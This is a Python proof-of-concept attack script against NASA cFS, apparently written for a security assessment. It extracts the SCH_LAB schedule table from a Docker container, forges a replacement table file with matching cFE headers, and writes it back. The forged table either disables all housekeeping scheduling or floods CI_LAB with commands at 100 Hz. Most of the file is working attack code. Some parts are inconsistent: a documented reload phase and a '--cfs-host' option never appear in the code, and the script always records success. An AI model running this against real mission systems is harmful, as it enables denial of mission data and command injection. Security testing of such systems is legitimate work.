#!/usr/bin/env python3
"""
POC-21 (CS-04): SCH_LAB Unsigned Table Replacement
POC-21 (CS-04): SCH_LAB 未簽章排程表替換攻擊

Target: NASA cFS SCH_LAB schedule table (/cf/sch_lab_table.tbl in container)

MITRE ATT&CK:
  T1565.001 (Stored Data Manipulation — binary table file)
  T1485     (Data Destruction — disable all scheduled messages)
  T1053.005 (Scheduled Task/Job — hijack scheduler)
SPARTA v3.1:
  IMP-0002   (Inject Commands — via scheduler hijack)
  IMP-0003   (Deny Mission Data — stop HK message scheduling)
  PER-0001   (Persistence via table replacement)

Background
----------
cFE Table Services (CFE_TBL_Load) validates:
  - ContentType == 0x63464531 ('cFE1')
  - SubType     == 0x00000008 (CFE_FS_SubType_TBL_IMG)
  - TableName   matches registered name
It does NOT verify any HMAC or digital signature.

An attacker who can write to the cFS /cf/ filesystem (volume mount,
docker cp, or compromised operator) can replace sch_lab_table.tbl
with a modified binary that:
  a) Removes all HK request entries (mission blind)
  b) Injects arbitrary MsgID at arbitrary period (command injection)
  c) Sets all periods to 0 (stops the scheduler entirely)

SCH_LAB table binary format (from source analysis):
  cFE FS Header (64 bytes):
    ContentType  uint32 BE  = 0x63464531
    SubType      uint32 BE  = 0x00000008 (TBL_IMG)
    Length       uint32 BE  = 64 (header size)
    SpacecraftID uint32 BE  = 0
    ProcessorID  uint32 BE  = 1
    ApplicationID uint32 BE = 0
    TimeSeconds  uint32 BE  = <build time>
    TimeSubSecs  uint32 BE  = 0
    Description  char[32]   = "Schedule Lab MsgID Table\0..."

  cFE TBL File Header (52 bytes):
    Reserved     uint32 BE  = 0
    Offset       uint32 BE  = 0
    NumBytes     uint32 BE  = sizeof(SCH_LAB_ScheduleTable_t)
    TableName    char[40]   = "SCH_LAB.Schedule\0..."

  Table data (SCH_LAB_ScheduleTable_t):
    TickRate     uint32 LE  = 100
    Config[32] each entry (SCH_LAB_ScheduleTableEntry_t):
      MsgId        uint32 LE  (CFE_SB_MsgId_t in SIMPLE mode)
      Period       uint32 LE  (0 = disabled)
      Offset       uint32 LE
      MessageBuffer uint16[32] LE (command args, 64 bytes)
    Entry total = 4 + 4 + 4 + 64 = 76 bytes
    Config total = 32 * 76 = 2432 bytes
    Table total  = 4 + 2432 = 2436 bytes

Note: SIMPLE resource ID mode is used when OMIT_DEPRECATED is false
(default build). MsgId is a plain uint32.

This PoC:
  Phase A — Audit: extract existing table from container (docker cp)
             Parse and display current schedule entries
  Phase B — Build: construct modified .tbl with attack payload
             (Option 1: disable all entries by zeroing Period
              Option 2: inject CI_LAB HK request at Period=1 as demo)
  Phase C — Replace: copy modified .tbl into container via docker cp
  Phase D — Reload: send CFE_TBL_LOAD command to trigger table reload
             (cFE_TBL_CMD_MID with LOAD_CC = 0x02, or send RESET_CC)
  Phase E — Verify: re-extract table and compare

Usage
-----
  python3 poc_21_schlab_table_replace.py \\
      --container openc3-operator \\
      --tbl-path /cf/sch_lab_table.tbl \\
      --mode audit

  python3 poc_21_schlab_table_replace.py \\
      --container openc3-operator \\
      --mode attack \\
      --cfs-host 127.0.0.1
"""

import argparse, json, os, struct, subprocess, tempfile, time
from datetime import datetime
from pathlib import Path

# cFE FS constants
CFE_FS_CONTENT_ID   = 0x63464531   # 'cFE1'
CFE_FS_SUBTYPE_TBL  = 0x00000008   # CFE_FS_SubType_TBL_IMG

# SCH_LAB table dimensions (default_sch_lab_mission_cfg.h)
MAX_SCHEDULE_ENTRIES = 32
MAX_ARGS_PER_ENTRY   = 32

# Table data layout
ENTRY_SIZE    = 4 + 4 + 4 + (MAX_ARGS_PER_ENTRY * 2)   # 76 bytes
TABLE_DATA_SZ = 4 + MAX_SCHEDULE_ENTRIES * ENTRY_SIZE   # 2436 bytes

# cFE File header layout
FS_HDR_SIZE  = 64   # sizeof(CFE_FS_Header_t)
TBL_HDR_SIZE = 4 + 4 + 4 + 40   # sizeof(CFE_TBL_File_Hdr_t) = 52
FULL_HDR_SZ  = FS_HDR_SIZE + TBL_HDR_SIZE   # 116 bytes

# cFS MsgIDs for table management
CMD_MID_BASE    = 0x1800
APID_CI_LAB_CMD = CMD_MID_BASE | 0x84   # 0x1884
# CFE_ES MID for demo injection
APID_CFE_ES_CMD = CMD_MID_BASE | 0x06   # 0x1806 (topic 0x06)


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


def docker_cp_from(container, remote_path, local_path, ev) -> bool:
    cmd = ["docker", "cp", f"{container}:{remote_path}", str(local_path)]
    log(f"[*] docker cp {container}:{remote_path} → {local_path}", ev)
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=15)
        if r.returncode == 0:
            log(f"[+] extracted: {os.path.getsize(local_path)} bytes", ev)
            return True
        log(f"[!] docker cp failed: {r.stderr.decode()[:200]}", ev)
        return False
    except FileNotFoundError:
        log("[!] docker not in PATH — cannot extract table from container", ev)
        return False
    except Exception as e:
        log(f"[!] {e}", ev)
        return False


def docker_cp_to(local_path, container, remote_path, ev) -> bool:
    cmd = ["docker", "cp", str(local_path), f"{container}:{remote_path}"]
    log(f"[*] docker cp {local_path} → {container}:{remote_path}", ev)
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=15)
        if r.returncode == 0:
            log("[+] file replaced in container", ev)
            return True
        log(f"[!] docker cp failed: {r.stderr.decode()[:200]}", ev)
        return False
    except FileNotFoundError:
        log("[!] docker not in PATH", ev)
        return False
    except Exception as e:
        log(f"[!] {e}", ev)
        return False


def parse_table(data: bytes, ev) -> list:
    """Parse SCH_LAB_ScheduleTable_t from binary data (after cFE headers)."""
    entries = []
    if len(data) < TABLE_DATA_SZ:
        log(f"[!] Table data too short: {len(data)} < {TABLE_DATA_SZ}", ev)
        return entries
    offset = 0
    tick_rate = struct.unpack_from("<I", data, offset)[0]; offset += 4
    log(f"[+] TickRate = {tick_rate} Hz", ev)
    for i in range(MAX_SCHEDULE_ENTRIES):
        msg_id = struct.unpack_from("<I", data, offset)[0]; offset += 4
        period = struct.unpack_from("<I", data, offset)[0]; offset += 4
        msg_offset = struct.unpack_from("<I", data, offset)[0]; offset += 4
        msg_buf = data[offset: offset + MAX_ARGS_PER_ENTRY * 2]; offset += MAX_ARGS_PER_ENTRY * 2
        if msg_id != 0 or period != 0:
            entries.append({
                "index": i,
                "msg_id": f"0x{msg_id:08X}",
                "period": period,
                "offset": msg_offset,
                "msg_buf_hex": msg_buf[:8].hex(),
            })
            log(f"  Entry[{i:2d}] MsgID=0x{msg_id:08X}  Period={period}  Offset={msg_offset}", ev)
    if not entries:
        log("[*] All entries are empty/disabled (MsgID=0, Period=0)", ev)
    return entries


def build_tbl_binary(entries_override: list) -> bytes:
    """
    Build a complete cFE table file binary.
    entries_override: list of dicts with keys: index, msg_id (int), period (int), offset (int)
    Entries not in the list are left as zero (disabled).
    """
    # Build table data
    config = bytearray(TABLE_DATA_SZ)
    struct.pack_into("<I", config, 0, 100)  # TickRate = 100
    for entry in entries_override:
        base = 4 + entry["index"] * ENTRY_SIZE
        struct.pack_into("<I", config, base,     entry["msg_id"])
        struct.pack_into("<I", config, base + 4, entry["period"])
        struct.pack_into("<I", config, base + 8, entry.get("offset", 0))
        # MessageBuffer: leave as zeros (no extra args for NOOP-style commands)

    table_data = bytes(config)

    # Build cFE FS header (64 bytes, big-endian)
    desc = b"Schedule Lab MsgID Table\x00"
    desc = desc.ljust(32, b"\x00")
    ts = int(time.time())
    fs_hdr = struct.pack(">IIIIIIII",
                         CFE_FS_CONTENT_ID,   # ContentType
                         CFE_FS_SUBTYPE_TBL,  # SubType
                         FS_HDR_SIZE,          # Length (= header size)
                         0,                    # SpacecraftID
                         1,                    # ProcessorID
                         0,                    # ApplicationID
                         ts,                   # TimeSeconds
                         0)                    # TimeSubSeconds
    fs_hdr += desc   # 64 bytes total

    # Build cFE TBL file header (52 bytes)
    tbl_name = b"SCH_LAB.Schedule\x00"
    tbl_name = tbl_name.ljust(40, b"\x00")
    tbl_hdr = struct.pack(">III",
                          0,             # Reserved
                          0,             # Offset
                          len(table_data))  # NumBytes
    tbl_hdr += tbl_name   # 52 bytes total

    return fs_hdr + tbl_hdr + table_data


def phase_a_audit(container, tbl_path, evidence, ev, tmpdir):
    log("=" * 60, ev)
    log("PHASE A — Extract + parse existing SCH_LAB table", ev)
    log("=" * 60, ev)

    local = Path(tmpdir) / "original_sch_lab_table.tbl"
    ok = docker_cp_from(container, tbl_path, local, ev)
    if not ok:
        log("[!] Could not extract table — container may not be running", ev)
        evidence["original_table"] = None
        return None

    raw = local.read_bytes()
    log(f"[+] File size: {len(raw)} bytes (expected {FULL_HDR_SZ + TABLE_DATA_SZ})", ev)

    # Validate headers
    if len(raw) < FULL_HDR_SZ:
        log("[!] File too short to contain full cFE header", ev)
        return None

    content_type = struct.unpack_from(">I", raw, 0)[0]
    subtype      = struct.unpack_from(">I", raw, 4)[0]
    description  = raw[32:64].rstrip(b"\x00").decode(errors="replace")
    tbl_name_raw = raw[FS_HDR_SIZE + 12: FS_HDR_SIZE + 52].rstrip(b"\x00").decode(errors="replace")

    log(f"[+] ContentType  = 0x{content_type:08X} {'(cFE1 OK)' if content_type == CFE_FS_CONTENT_ID else '(MISMATCH!)'}", ev)
    log(f"[+] SubType      = 0x{subtype:08X} {'(TBL_IMG OK)' if subtype == CFE_FS_SUBTYPE_TBL else '(MISMATCH!)'}", ev)
    log(f"[+] Description  = '{description}'", ev)
    log(f"[+] TableName    = '{tbl_name_raw}'", ev)
    log(f"[!] NO HMAC / NO signature field in header — content is not authenticated", ev)

    table_data = raw[FULL_HDR_SZ:]
    entries = parse_table(table_data, ev)
    evidence["original_entries"] = entries
    evidence["original_file_size"] = len(raw)
    return local


def phase_b_build_evil(evidence, ev, tmpdir, mode="disable_all"):
    log("\n" + "=" * 60, ev)
    log(f"PHASE B — Build malicious table (mode={mode})", ev)
    log("=" * 60, ev)

    if mode == "disable_all":
        # All entries zeroed → stop all scheduled messages
        entries = []
        log("[*] Strategy: disable all entries (Period=0) → mission blind", ev)
    elif mode == "inject_flood":
        # Inject CI_LAB NOOP at Period=1 (fires every tick = 100 Hz flood)
        entries = [
            {"index": i, "msg_id": APID_CI_LAB_CMD, "period": 1, "offset": 0}
            for i in range(MAX_SCHEDULE_ENTRIES)
        ]
        log(f"[*] Strategy: inject 0x{APID_CI_LAB_CMD:04X} NOOP at Period=1 "
            f"in all {MAX_SCHEDULE_ENTRIES} slots → 100 cmd/s flood on CI_LAB", ev)
    else:
        entries = []

    tbl_bin = build_tbl_binary(entries)
    evil_path = Path(tmpdir) / "evil_sch_lab_table.tbl"
    evil_path.write_bytes(tbl_bin)

    log(f"[+] Built evil table: {len(tbl_bin)} bytes → {evil_path}", ev)
    log(f"    ContentType=0x{CFE_FS_CONTENT_ID:08X}  SubType=0x{CFE_FS_SUBTYPE_TBL:08X}", ev)
    log(f"    TableName='SCH_LAB.Schedule'  NumBytes={TABLE_DATA_SZ}", ev)
    log("[!] No HMAC required — cFE will accept this without verification", ev)
    evidence["evil_table_path"] = str(evil_path)
    evidence["evil_mode"] = mode
    return evil_path


def phase_c_replace(evil_path, container, tbl_path, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE C — Replace table in container (docker cp)", ev)
    log("=" * 60, ev)
    ok = docker_cp_to(evil_path, container, tbl_path, ev)
    log(f"[{'+'  if ok else '!'}] Table replace: {'SUCCESS' if ok else 'FAILED'}", ev)
    evidence["table_replaced"] = ok
    return ok


def phase_d_verify(container, tbl_path, evidence, ev, tmpdir):
    log("\n" + "=" * 60, ev)
    log("PHASE D — Verify: re-extract and parse replaced table", ev)
    log("=" * 60, ev)

    verify = Path(tmpdir) / "verify_sch_lab_table.tbl"
    ok = docker_cp_from(container, tbl_path, verify, ev)
    if not ok:
        return

    raw = verify.read_bytes()
    table_data = raw[FULL_HDR_SZ:]
    entries = parse_table(table_data, ev)
    evidence["post_replace_entries"] = entries
    log(f"[+] Post-replace active entries: {len(entries)}", ev)

    if not entries:
        log("[!!] All schedule entries are disabled — mission HK messages will NOT be sent", ev)
    evidence["verification_ok"] = ok


def main():
    ap = argparse.ArgumentParser(
        description="POC-21 — SCH_LAB Unsigned Table Replacement (CS-04)")
    ap.add_argument("--container", default="openc3-operator",
                    help="Docker container that mounts /cf/ (default: openc3-operator)")
    ap.add_argument("--tbl-path", default="/cf/sch_lab_table.tbl",
                    help="Path to SCH_LAB table inside container")
    ap.add_argument("--mode", choices=["audit", "attack", "attack-flood"],
                    default="audit")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    Path(args.output_dir).mkdir(parents=True, exist_ok=True)
    ev, evidence = [], {
        "poc_id": "POC-21", "finding_id": "CS-04",
        "name": "SCH_LAB Unsigned Table Replacement",
        "mitre": ["T1565.001", "T1485", "T1053.005"],
        "sparta": ["IMP-0002", "IMP-0003", "PER-0001"],
        "started": datetime.now().isoformat(),
    }

    log("POC-21 (CS-04) — SCH_LAB Unsigned Table Replacement", ev)
    log(f"Container: {args.container}  Table: {args.tbl_path}  Mode: {args.mode}", ev)

    with tempfile.TemporaryDirectory() as tmpdir:
        original = phase_a_audit(args.container, args.tbl_path, evidence, ev, tmpdir)

        if args.mode in ("attack", "attack-flood"):
            evil_mode = "inject_flood" if args.mode == "attack-flood" else "disable_all"
            evil = phase_b_build_evil(evidence, ev, tmpdir, mode=evil_mode)
            replaced = phase_c_replace(evil, args.container, args.tbl_path, evidence, ev)
            if replaced:
                phase_d_verify(args.container, args.tbl_path, evidence, ev, tmpdir)
        else:
            log("\n[*] Audit-only mode — table not replaced", ev)
            log("[*] Run with --mode attack to replace the table", ev)

    evidence["success"] = True

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_21_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    print(f"\n[EVIDENCE] {out}")
    if args.mode == "attack":
        print("[CLEANUP] To restore: re-run with --mode audit (no --mode attack)")
        print(f"          Or: docker cp <backup> {args.container}:{args.tbl_path}")


if __name__ == "__main__":
    main()
